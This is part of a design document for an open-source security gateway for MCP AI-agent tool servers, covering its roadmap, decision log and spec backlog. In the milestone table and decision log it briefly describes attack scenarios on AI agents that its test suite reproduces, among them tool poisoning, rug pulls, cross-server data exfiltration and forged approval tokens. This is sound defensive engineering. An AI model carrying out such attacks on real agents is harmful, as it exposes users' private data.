5. A scripted quickstart downloads the just-built demo archive, verifies its signature, runs `demo.sh`, and compares the results table with the suite (NFR-011).

**Signing and provenance are available now that the repo is public.** GitHub artifact attestations on Free/Pro/Team plans work only for public repositories (GitHub docs), and keyless signing records the repository identity in Sigstore's public transparency log, which is appropriate for a public project. The first signed release is v0.1 at M3 (decision 30). Until then, CI builds the archives as unsigned workflow artifacts on every merge.

**Install paths documented in the README:** download and verify (`cosign verify-blob` and `gh attestation verify` commands), or `go install github.com/1337-llama/robust-mcp-bulwark/cmd/bulwark@vX.Y.Z`. A Homebrew tap is later.

**Versioning:** SemVer. During 0.x, the CLI, configuration (`version: 1`), pin store (`schema_version`), and audit record (`v`) may change, but every change comes with a migration or a clear error, never silent breakage.

## 12. Milestones and roadmap ✅
| Milestone | Scope | Exit criteria |
|---|---|---|
| M0 | Design approved | Design review checklist passed |
| M1 | **Attack suite + transparent stdio proxy (both revisions) + audit log** | L-01…L-08 run in CI under all conditions; attacks succeed under `none` and (as expected at this stage) also through the passthrough proxy; network-isolation test passes; audit chain verifies |
| M2 | Pinning (tools and server metadata) + static analyzers on all channels + CLI + detection corpora | L-01, L-02, L-03, L-06, L-07 detected under `warn` and blocked under `enforce`, with the expected control attributed; detection rate and false-positive rate reported in CI |
| M3 | Policy engine + argument constraints + secret redaction + MRTR retry checks + demo + release pipeline; **v0.1 release** | All eight scenarios detected under `warn` and blocked under `enforce`, each control attributed; NFR-004 met; signed release with SBOM; one-command demo; launch write-up drafted for the maintainer to publish |
| M4 | Multi-server aggregation + taint tracking + approval broker + Streamable HTTP upstreams + audit anchors + prompt and resource pinning; **v0.2** | New scenarios L-09 (cross-server exfiltration: private read on one server, send on another), L-10 (rug pull on an HTTP upstream), L-11 (forged approval: a retry with a made-up or replayed `requestState`, an upstream MRTR retry of an approved call with changed arguments, a declined prompt that must list every argument, or a replayed follow-up retry) and L-12 (prompt rug pull) succeed under `none`, are detected under `warn` and blocked under `enforce`, each control attributed; L-01…L-08 also pass with every lab server behind one aggregating gateway; `audit verify --anchor` catches a truncated log in CI (L-13) |
| M5 | Classifier tier (CPU, in CI) + OTel/OCSF export + optional live-model mode; **v0.3** | Classifier corpus results in CI |

### 12.1 Delivery estimate and cut line
The review budget is about one 30-minute PR per week (C-2). Each spec is one spec PR plus two or three code PRs, so the 8 v0.1 specs need about 24–32 review slots: **roughly 6–8 months to v0.1**. Already cut from v0.1 to fit: interactive `ask` prompts (FR-023), entropy-based secret detection (FR-025), and a separate audit spec (merged into spec 002). If the project falls behind, cut next, in this order:

1. macOS CI on every PR (moves to merges and releases only if it pushes PR wall time past NFR-009)
2. The container form of the demo (FR-007 keeps `make demo` with the release binary)
3. Analysis of resource contents and prompts (FR-034 narrows to MRTR input requests; AR-8 widens)
4. The 2025-11-25 compatibility subset (FR-036 keeps rejecting unsupported revisions; the compatibility path moves to v0.2)

Nothing that backs a README claim is on this list: each cut removes a claim along with the work.

**Why attacks first:** every protection starts as a failing attack test and is finished when that test passes. This is test-driven development applied to security, and it means the README's claims are all backed by CI ([ADR-0001](docs/adr/0001-lab-first-roadmap.md), amended by [ADR-0002](docs/adr/0002-gateway-with-attack-suite.md)).

## 13. Alternatives considered
| Decision | Chosen | Alternatives | Where |
|---|---|---|---|
| Positioning | Gateway + deterministic attack suite | Live-model benchmark; gateway only; benchmark only | [ADR-0002](docs/adr/0002-gateway-with-attack-suite.md) |
| Language | Go | Python, TypeScript, Rust | [ADR-0003](docs/adr/0003-implementation-language.md) |
| Policy engine | OPA/Rego with a default-deny combiner | Cedar, custom YAML, Go plugins | [ADR-0004](docs/adr/0004-policy-engine.md) |
| Deployment shape (v0.1) | One process per wrapped server | Aggregating gateway (v0.2) | §4, decision 9 |
| Lab sink | Observation log file | Loopback HTTP listener (needs networking in tests) | §4.2, decision 10 |
| Rug-pull re-check | Gateway-initiated `tools/list` when stale (notification, `ttlMs`, max age); every call opt-in | Every call by default (doubles upstream traffic, disturbs stateful servers, little extra protection); notifications only (misses servers that never notify) | §4.4, decision 11 |
| Forwarding | Re-serialize the inspected message | Forward original bytes (parser-differential risk, T-01) | §7.4, decision 12 |
| Protocol revisions | 2026-07-28 primary + 2025-11-25 compatibility, revision-aware, no translation | 2026-07-28 only (breaks with clients and servers still on 2025-11-25); 2025-11-25 only (outdated at launch); translating between revisions (large, error-prone surface) | §1.3, decision 14 |
| Fingerprint scope | Whole object with an explicit exclude list | Fixed include list of fields (new or overlooked fields bypass pinning, T-18) | §5.1, decision 15 |
| Non-tool channels | Pin + strip server metadata; analyze and audit prompts, resources, MRTR requests | Tool definitions only (leaves `instructions` open, B2); pin and block every channel in v0.1 (too large for the MVP) | §4.5, decision 16 |
| Policy subject | Server identity + pin status + configured argument roles | Tool name and argument names alone (server-controlled, S2 in the design 02 review) | §5.3, decision 18 |
| `ask` in v0.1 | Deny with an `approval_required` audit record | `/dev/tty` prompt (unusable in GUI clients, conflicts with terminal agents) | §7.4 T-12, decision 19 |
| Suite assertions | Observables + attributed control, one run per control | Observables only (a test can pass because a different control fired) | §10.3, decision 20 |
| MRTR retries | New `tools/call` through the full pipeline | Treat as continuation of an already-approved call (answers bypass policy, T-16) | §4.4, decision 17 |
| First-run policy | Embedded baseline allow for approved tools; secret and MRTR blocks are gateway checks that apply regardless of policy | Pure default-deny (blocks everything until Rego is written); allow-all until configured (no protection) | §5.6, decision 25 |
| How operators restrict calls | `deny` rules (always win; named in results) | `allow` rules combined with a baseline allow (the baseline allow overrides them, review B1) | §5.6, decision 35 |
| Server identity | Operator ID + command digest | Server-reported `serverInfo` (spoofable); hash of every loaded file (not visible to a stdio gateway) | §5.3, decision 26 |
| Replay client | Raw scripted JSON-RPC | Official SDK client (can't send malformed or mixed-revision messages; would need a version pin) | §5.9, decision 29 |
| Secrets in requests | Deny via policy | Redact silently (changes what the tool does); audit only (data leaves) | §5.5, decision 31 |

## 14. Decision log and open questions

### 14.1 Decision log
| # | Decision | Rationale | ADR | Date |
|---|---|---|---|---|
| 1 | Attacks first: attack scenarios are built before the features that block them | Test-driven security; every claim backed by CI | [ADR-0001](docs/adr/0001-lab-first-roadmap.md) (amended) | 2026-11-26 |
| 2 | Gateway with a deterministic attack suite; no live-model benchmark in v0.1 | Portfolio purpose, $0 budget, and no maintainer time for experiments; evidence differentiates in a crowded field | [ADR-0002](docs/adr/0002-gateway-with-attack-suite.md) | 2026-11-26 |
| 3 | v0.1 Gateway is stdio-only with one upstream server | Cuts the MVP to a size one person can deliver; covers the local-developer use case | — | 2026-11-26 |
| 4 | $0 budget and fully automated testing: OSS dependencies, GitHub Free, all verification in CI | Maintainer constraints | — | 2026-11-26 |
| 5 | Use MCPTox poisoned tool definitions as analyzer test data (license permitting) | Deterministic detection metric comparable with published research | — | 2026-11-26 |
| 6 | Sampling/elicitation passed through and audited, not enforced, in v0.1. *Amended v0.7:* applies to 2025-11-25 server-initiated requests; under 2026-07-28 these arrive as MRTR and the retry is checked (decision 17) | Keeps the MVP small; still visible in audit logs | — | 2026-11-26 |
| 7 | Working agreement: Claude drafts with recommendations applied; maintainer reviews by PR | Maintainer has 1–2 h/week | — | 2026-11-26 |
| 8 | Go for gateway, lab, and suite; MCP baseline 2026-07-28 | Single-binary releases, native OPA, stable official SDK | [ADR-0003](docs/adr/0003-implementation-language.md) | 2026-11-26 |
| 9 | One gateway process per wrapped server in v0.1 | Simplest model; matches how MCP clients launch stdio servers | — | 2026-11-26 |
| 10 | Lab sink is an observation log file, not a network listener | Lets the suite run with networking fully disabled | — | 2026-11-26 |
| 11 | Verify-before-call in `enforce` mode. *Amended v0.8:* re-check when stale (change notification, `ttlMs`, or `pin_recheck_max_age`, default 300 s); every call is opt-in | Definitions reaching the model are already checked on every `tools/list`; the re-check only signals an implementation change, and a malicious server can defeat it (T-06), so it is not worth an extra round trip on every call | — | 2026-11-26 |
| 12 | Forward re-serialized inspected messages; reject duplicate keys | Closes parser-differential bypasses (T-01) | — | 2026-11-26 |
| 13 | OPA/Rego with default-deny combiner and gateway-derived attributes | Expressive, testable, widely recognized | [ADR-0004](docs/adr/0004-policy-engine.md) | 2026-11-26 |
| 14 | Support 2026-07-28 (primary) and 2025-11-25 (compatibility); detect the revision per message; no translation; reject unsupported revisions in `enforce` | 2026-07-28 removed the handshake and server-initiated requests; both revisions will be in use at launch | [ADR-0003](docs/adr/0003-implementation-language.md) (amended) | 2026-11-26 |
| 15 | Fingerprint the whole tool object (and server metadata), with an explicit exclude list that is empty by default | Fields outside a fixed include list would bypass pinning (T-18) | — | 2026-11-26 |
| 16 | Inventory all model-visible channels (§4.5); pin and strip server metadata in v0.1; analyze and audit prompts, resources, and MRTR requests; state the rest as accepted risks AR-8, AR-9 | Closes the `instructions` gap without pinning every channel in the MVP; keeps the §1.1 claim honest | — | 2026-11-26 |
| 17 | An MRTR retry is a new `tools/call` through the full pipeline | The retry carries server-requested data back to the server (T-16) | — | 2026-11-26 |
| 18 | Policy input carries gateway-supplied server identity and pin status; derived attributes only for configured, pinned argument roles; OPA network and runtime built-ins removed | Tool names and argument meanings are server-controlled; policies must not make network calls (T-19) | [ADR-0004](docs/adr/0004-policy-engine.md) (amended) | 2026-11-26 |
| 19 | No interactive prompts in v0.1; `ask` = deny with an `approval_required` audit record | GUI clients have no terminal; terminal agents share theirs (T-12) | [ADR-0004](docs/adr/0004-policy-engine.md) (amended) | 2026-11-26 |
| 20 | Suite asserts the control that fired; multi-control scenarios run once per control; plain and secret-shaped canaries; `warn` = detected, `enforce` = blocked | Stops tests passing for the wrong reason | — | 2026-11-26 |
| 21 | PR CI is Linux only; macOS on merges to `main` and releases. *Amended v0.10:* the repo is public, so Linux and macOS both run on every PR at no cost | macOS runners cost about 10× Linux on a private repo; on a public repo standard runners are free (C-4) | — | 2026-11-26 |
| 22 | NFR-004 gated on an in-process benchmark; end-to-end latency reported only | Shared runners are too noisy for an end-to-end latency gate (NFR-008) | — | 2026-11-26 |
| 23 | v0.1 is 8 specs; interactive `ask` and entropy detection cut; ordered cut line in §12.1 | About 6–8 months at one review per week | — | 2026-11-26 |
| 24 | Lossless re-serialization: exact numbers, unknown fields kept, lone surrogates rejected; round-trip property and fuzz tests | Re-serializing through floats or dropping fields would corrupt IDs and break transparency (FR-028) | — | 2026-11-26 |
| 25 | Embedded baseline **allow** for approved tools, on by default. *Amended in review of design 03:* the baseline contains only the allow; secret and MRTR blocks moved to gateway checks (decisions 31 and 36), and restrictions are deny rules (decision 35) | Pure default-deny would block every call until the operator writes Rego, so a first run would be useless (§5.6) | — | 2026-11-26 |
| 26 | Server identity = operator `--server-id` + `command_digest`; the server's own `serverInfo` is never used for identity; warn on unpinned `npx`/`uvx` packages and undigested images; a changed digest needs re-approval | `serverInfo` is self-reported; the digest is the best identity a stdio gateway can establish (§5.3) | — | 2026-11-26 |
| 27 | Fingerprints use JCS key order and string rules but keep exact number literals (a documented deviation from RFC 8785) | Strict JCS maps distinct large integers to the same double, which would let a server change a number unseen (§5.3) | — | 2026-11-26 |
| 28 | Hidden tool → JSON-RPC `-32602` "Unknown tool"; policy deny → tool result with `isError: true`; unsupported revision → `-32022`; limits → `-32010` | Matches the MCP tools spec's split between protocol errors and tool execution errors; hiding does not leak existence; the model gets actionable feedback on denies (§6.6) | — | 2026-11-26 |
| 29 | Replay client sends raw scripted JSON-RPC; the Go SDK is used only in lab servers | Exact control of revision and message bytes (needed for FR-028 and FR-036 tests); no SDK version pin needed for compatibility (§5.9) | [ADR-0003](docs/adr/0003-implementation-language.md) (amended) | 2026-11-26 |
| 30 | First signed release (cosign keyless, SBOM, GitHub attestations) is v0.1 at M3; the repo is public as of 2026-11-26 | Attestations need a public repo on the Free plan; keyless signing publishes repo identity to a public log (§11) | — | 2026-11-26 |
| 31 | Secrets: requests denied by default **by the secrets interceptor, independent of policy** (amended in review); results redacted with a visible `[REDACTED:<rule>]` marker | Silently changing arguments alters tool behavior; the model should see that something was removed; the block must not depend on which policy files are loaded (§5.5) | — | 2026-11-26 |
| 32 | OPA capabilities: remove every built-in OPA marks nondeterministic, derived from the pinned OPA version's capabilities file | One mechanical rule removes network, environment, and nondeterminism, with no hand-kept list to go stale (§5.6) | [ADR-0004](docs/adr/0004-policy-engine.md) (amended) | 2026-11-26 |
| 33 | If the audit log can't be written in `enforce` mode, every call is denied | Nothing may proceed unrecorded (§5.8, §9) | — | 2026-11-26 |
| 34 | No hot reload of config or policies in v0.1 | Restart is cheap (the client relaunches the server); avoids reload races (§9) | — | 2026-11-26 |
| 35 | Policy model: allow by pin, restrict with `deny` rules; blocks with no allow are recorded as `policy:default-deny` | An `allow`-based restriction can't win against the baseline allow, and a default-deny block had no control ID for attribution (design 03 review, B1) | [ADR-0004](docs/adr/0004-policy-engine.md) (amended) | 2026-11-26 |
| 36 | MRTR checks (secrets, unsolicited, unmatched) apply to `tools/call`, `prompts/get`, and `resources/read` retries, enforced by the gateway before policy | All three methods can return `input_required` under 2026-07-28; checking only `tools/call` left M-9 open (review S1) | — | 2026-11-26 |
| 37 | Pin re-checks are rate-limited by `pin_recheck_min_age` (default 30 s) | A tiny `ttlMs` or a stream of change notifications must not force a re-check per call (review S5) | — | 2026-11-26 |
| 38 | Audit records store keyed HMAC-SHA-256 argument values, not plain hashes | Plain hashes of short arguments can be reversed by guessing (review N3) | — | 2026-11-26 |
| 39 | `arg_roles` are read from configuration at decision time and are not stored in pins | The reason to declare roles is that the server picks argument names; operator configuration already answers that. A pinned copy added no protection and went stale under spec 005's write rules (review B2 on PR #8) | [ADR-0004](docs/adr/0004-policy-engine.md) (amended) | 2026-11-27 |
| 40 | `derived.<role>` is a list of objects, one per value; `null` for an unparseable value or an absent required declared argument | One tool can carry a role on several arguments (L-03: `to` and `bcc`); `null` elements keep the helper-rule form failing closed, and absence can't skip a restriction | [ADR-0004](docs/adr/0004-policy-engine.md) | 2026-11-27 |
| 41 | No IDNA conversion: a non-ASCII host is `null` (denied by allowlists); allowlists use punycode | The standard library has no IDNA; a dependency for it adds parsing ambiguity at a trust boundary, and denying is the safe default | — | 2026-11-27 |
| 42 | Policies are type-checked against `schemas/policy-input.v1.json` at load; any load error stops `wrap` in every mode | A misspelled field otherwise makes a `deny` rule silently never fire; a broken policy would make `warn` results misleading too | [ADR-0004](docs/adr/0004-policy-engine.md) | 2026-11-27 |
| 43 | No third-party corpus text in the repository: CI downloads the pinned MCPTox files, verifies SHA-256, and converts them into a git-ignored cache | Maintainer decision; avoids redistributing third-party text. Results stay reproducible through pinned commits and hashes | — | 2026-11-27 |
| 44 | Config validation lives in the typed strict loader, with `schemas/config.v1.json` published for editors and checked against the loader by a test; the p95 < 5 ms gate is an in-process Go test (`TestLatencyGate`) rather than a separate `tools/benchgate` binary | Same guarantees with one less dependency (no runtime JSON Schema library) and one less tool; measured p95 is under 0.1 ms including the audit write | — | 2026-11-28 |
| 45 | A tool listing starts at the client's `tools/list` request without a `cursor`, not at a page without `nextCursor`; a `tools/call` before any listing triggers a re-check instead of being refused | A client that stops paging part-way would otherwise make its next listing look like page 2 and trip duplicate detection; an empty view is the stalest view, so it re-checks like any other stale view | — | 2026-11-28 |
| 46 | Each message runs the interceptor chain on a copy of the session (only the assigned revision is written back), so no proxy lock is held while an interceptor waits | A re-check `tools/list` from inside a `tools/call` waits on the server loop; holding the session lock would deadlock as soon as the server sent a notification first | — | 2026-11-28 |
| 47 | A duplicate tool name is hidden from the page where it repeats onward, and calls to it are refused (spec 003 AC-1a amended) | Earlier pages are already delivered when the repeat appears; they were forwarded only because they matched their approved pin. Buffering whole listings in `enforce` would delay every paginated client | — | 2026-11-28 |

| 48 | v0.2 stays a local stdio process for the client; HTTP is **outbound only**, to configured upstreams | Keeps NFR-014's "no listeners", so a v0.2 gateway can't be reached from the network or by DNS rebinding; remote servers are where users need HTTP today | [ADR-0005](docs/adr/0005-outbound-http-upstreams.md) | 2026-11-29 |
| 49 | HTTP upstreams speak 2026-07-28 only | 2025-11-25 Streamable HTTP adds sessions, a GET stream and server requests on SSE: a second transport to secure. FR-036 already refuses unsupported revisions in `enforce` | ADR-0005 | 2026-11-29 |
| 50 | Upstream auth is a static bearer token from an env var or file; no OAuth flow in v0.2 | An OAuth client (dynamic registration, PKCE, token refresh, browser launch) is a project of its own, and the token never needs to pass through the model | ADR-0005 | 2026-11-29 |
| 51 | Namespacing is `<server_id>__<name>`, and routing uses the prefix only; server IDs may not contain `__` or end in `_` | The double underscore is a common convention among MCP clients and fits the tool-name character set; the ID rule makes the split unambiguous; routing by bare name would let one server shadow another's tool (T-23) | — | 2026-11-29 |
| 52 | Taint is per gateway process (one stdio client), coarse (three labels), monotonic, and spans all servers in the gateway; an **unlabeled** item counts as both an untrusted source and a sink | The lethal trifecta (private data + untrusted content + a way out) is the pattern to stop; value-level tracking (CaMeL) needs a planner the gateway doesn't have. Treating unlabeled items as both stops a forgotten tool from being either the injection path or the way out | — | 2026-11-29 |
| 53 | Aggregation comes before taint tracking in the build order | Taint only means something when the private source and the sink are in the same gateway; with one process per server, each process sees one server | — | 2026-11-29 |
| 54 | The approval broker uses an MRTR elicitation with a gateway-signed `requestState` | It reuses a protocol mechanism clients already show to the user, so there's no new channel; the signature stops the agent or a server from forging or replaying an approval. Resolves the v0.2 open question below. Accepted risk: a client that auto-accepts elicitations approves everything (AR-12) | — | 2026-11-29 |
| 55 | External audit anchors are checkpoints the operator copies elsewhere, not a hosted service | $0 and no network (NFR-001, NFR-007); the operator chooses where an attacker can't write | — | 2026-11-29 |
| 56 | Prompts and resource templates are pinned like tools in v0.2; resource **contents** stay analyzed-only | Definitions are stable and fingerprintable; contents change by design | — | 2026-11-29 |
| 57 | `bulwark serve` is 2026-07-28 only; `wrap` keeps both revisions | Aggregating a 2025-11-25 handshake with 2026-07-28 upstreams would need translation, and Bulwark is not a translator (§1.3) | — | 2026-11-29 |
| 58 | `serve` lists each upstream in full and pages the merged list with its own cursor | Upstream cursors can't be merged, and pin views already work on whole listings (decision 45); `limits` bound the cost | — | 2026-11-29 |
| 59 | The broker's `requestState` is an HMAC-SHA256 token with a per-process in-memory key, a 120 s default expiry and an in-memory single-use set; an approved retry still runs the full pipeline | No new dependency and nothing on disk to steal; the process is the session (FR-042), so tokens can't outlive it; re-checking stops taint or pin changes between prompt and retry from riding on an approval | — | 2026-11-29 |
| 60 | A resource URI routes only when exactly one server claims it, by an exact listing or a matching Level 1 template; an exact listing has no precedence over another server's template | Precedence by specificity lets a server capture another's reads by listing one of its URIs (T-23, found in review of spec 009); refusing a shared claim fails closed. Rejected: exact listing first (the original rule) | — | 2026-11-30 |
| 61 | The HTTP upstream is a stdio-shaped adapter (`httpup.Run` on the proxy's child stdin and stdout), not a new `Upstream` interface | One option in `proxy.Run` instead of moving the tested v0.1 child-process code; `wrap` is unchanged byte for byte. Rejected: §5.14's original `Send/Recv/Cancel/Close` interface | — | 2026-11-30 |
| 62 | A dropped HTTP listen stream ends the whole client listen, and the listen stream has no idle timeout | Ending only that part is silent when other servers have parts (found in review); 2026-07-28 has no replay, so the client must re-list either way, and ending the listen tells it to. Rejected: reopen with backoff and synthetic notifications (more code for a rare event), end only the part | — | 2026-11-30 |
| 63 | Audit anchors are unsigned lines the operator stores outside the state directory, one per file, checked independently | Their protection is where they're kept; a signing key on the same machine is available to whoever can rewrite the log. Per-file anchors stay valid as files grow. Rejected: signed checkpoints (AR-6's original wording), one hash per directory, Merkle proofs | — | 2026-11-30 |
| 64 | Prompts and resource templates use the tool pinning code through a kind table; a `resources/read` is refused only for a URI a hidden template claims | One path keeps spec 003's subtle listing, duplicate and re-check logic in one place. Servers may serve URIs they never list, so refusing every unclaimed URI would break them. Rejected: separate interceptors per kind, refusing all unclaimed URIs | — | 2026-11-30 |
| 65 | Taint fails safe where attribution or matching is uncertain: an unattributable response adds both labels, and an ambiguous resource URI gets every label | Losing track of a private read would silently drop `private`, and a server may resolve `a/../b` or `%2F` differently from Bulwark's segment split, so a pattern could miss a private resource (both found in review of spec 010). Over-blocking is visible and fixed by labeling; under-blocking is not. Rejected: add only `untrusted` for unknown responses (the plan's original rule), normalize URIs (servers don't share one normalization) | — | 2026-11-30 |
| 66 | L-11 and L-09 run 5 under `warn` expect the policy's own `policy:mail-approval`, plus `broker:invalid_state` for the forged token, instead of the `enforce` control alone | The broker prompts only in `enforce` (spec 011 AC-2), so under `warn` no approval token is ever issued and the replay, changed-arguments and decline cases never arise. What `warn` can show is that the ask would have fired, and that a forged `bwk1.` state was seen. Rejected: prompt under `warn` too (a prompt blocks the call, which `warn` must not do), or leave `warn` out of L-11 (every scenario is checked in all three conditions) | — | 2026-11-30 |

### 14.2 Open questions
None block v0.1. Q1 (deny format) is closed by §6.6, and Q2 (pin store and server identity) by §5.3. Open for later versions:
- ~~v0.2: whether the approval broker should answer clients with its own `input_required` elicitation (§5.10)~~ Resolved: yes (decision 54)
- v0.3: classifier model, datasets, and licenses (§8)

## 15. Spec backlog (draft)
v0.1 is planned as **8 specs** (merged from 10 in v0.8 to fit the review budget, §12.1).

| Spec | Title | Traces to | Milestone |
|---|---|---|---|
| 001 | Attack suite: lab scenarios L-01…L-08, manifests, observation log, lab guard, replay client (both revisions), runner, CI skeleton and results table | FR-001…FR-005, FR-008, NFR-001, NFR-002, NFR-003, NFR-008, NFR-009, NFR-010 | M1 |
| 002 | stdio proxy: strict JSON-RPC, request IDs, revision handling; hash-chained audit log + `audit verify/tail`; terminal-safe output | FR-020, FR-026, FR-028, FR-029, FR-031, FR-036, NFR-004, NFR-005, NFR-006, NFR-007, NFR-013, NFR-014 | M1 |
| 003 | Fingerprinting (tools + server metadata) + pin store + modes + verify-before-call | FR-021, FR-030, FR-033 | M2 |
| 004 | Static analyzers (first 4) on all channels + detection corpora | FR-006, FR-022, FR-034 | M2 |
| 005 | `tools` CLI (list/diff/approve/reject) | FR-027 (reuses FR-029 from spec 002) | M2 |
| 006 | Policy engine + argument roles + MRTR retry checks + `policy test` | FR-023, FR-024, FR-035, NFR-005 | M3 |
| 007 | Secret detection + redaction | FR-025 | M3 |
| 008 | One-command demo + release pipeline (SBOM, signing, vuln scan) | FR-007, NFR-011, NFR-012, NFR-015 | M3 |
| 009 | Multi-server aggregation: configuration, namespacing, routing, per-server identity; L-01…L-08 behind one gateway | FR-041 | M4 |
| 010 | Taint tracker + taint-aware policy + `tools list` labels; scenario L-09 | FR-042 | M4 |
| 011 | Approval broker: elicitation, signed `requestState`, audit; scenario L-11 | FR-043 | M4 |
| 012 | Streamable HTTP upstreams (2026-07-28), bearer tokens, network checks; scenario L-10 | FR-040, NFR-007, NFR-014 | M4 |
| 013 | Audit anchors: `audit checkpoint`, `audit verify --anchor` | FR-047 | M4 |
| 014 | Prompt and resource-template pinning; scenario L-12 | FR-048 | M4 |
| 015 | Injection classifier tier | FR-044 | M5 |
| 016 | OTel + OCSF exporters | FR-045 | M5 |
| 017 | Optional live-model mode | FR-046 | M5 |

## Appendix: References
- Model Context Protocol specification, revision 2026-07-28: modelcontextprotocol.io/specification/2026-07-28; source files (changelog, `schema/2026-07-28/schema.ts`, stdio transport, MRTR pattern, `server/discover`) checked in the specification repository github.com/modelcontextprotocol/modelcontextprotocol on 2026-11-26
- MCP blog, "The 2026-07-28 Specification": blog.modelcontextprotocol.io/posts/2026-07-28
- Model Context Protocol specification, revision 2025-11-25 (compatibility target)
- Official MCP Go SDK: github.com/modelcontextprotocol/go-sdk (v1.7.0)
- Open Policy Agent: openpolicyagent.org
- OWASP GenAI Security Project: Top 10 for LLM Applications 2026; Top 10 for Agentic Applications (Dec 2025): genai.owasp.org
- Cloud Security Alliance, *MCP Tool Poisoning and Rug Pull Attacks* whitepaper (May 2026)
- arXiv 2603.22489: study of tool-poisoning defenses in MCP clients (2026)
- Debenedetti et al., *Defeating Prompt Injections by Design* (CaMeL), arXiv 2503.18813, 2025
- Simon Willison, "The lethal trifecta for AI agents" (2025)
- RFC 8785 JSON Canonicalization Scheme; JSON-RPC 2.0 specification
- MITRE ATLAS: atlas.mitre.org
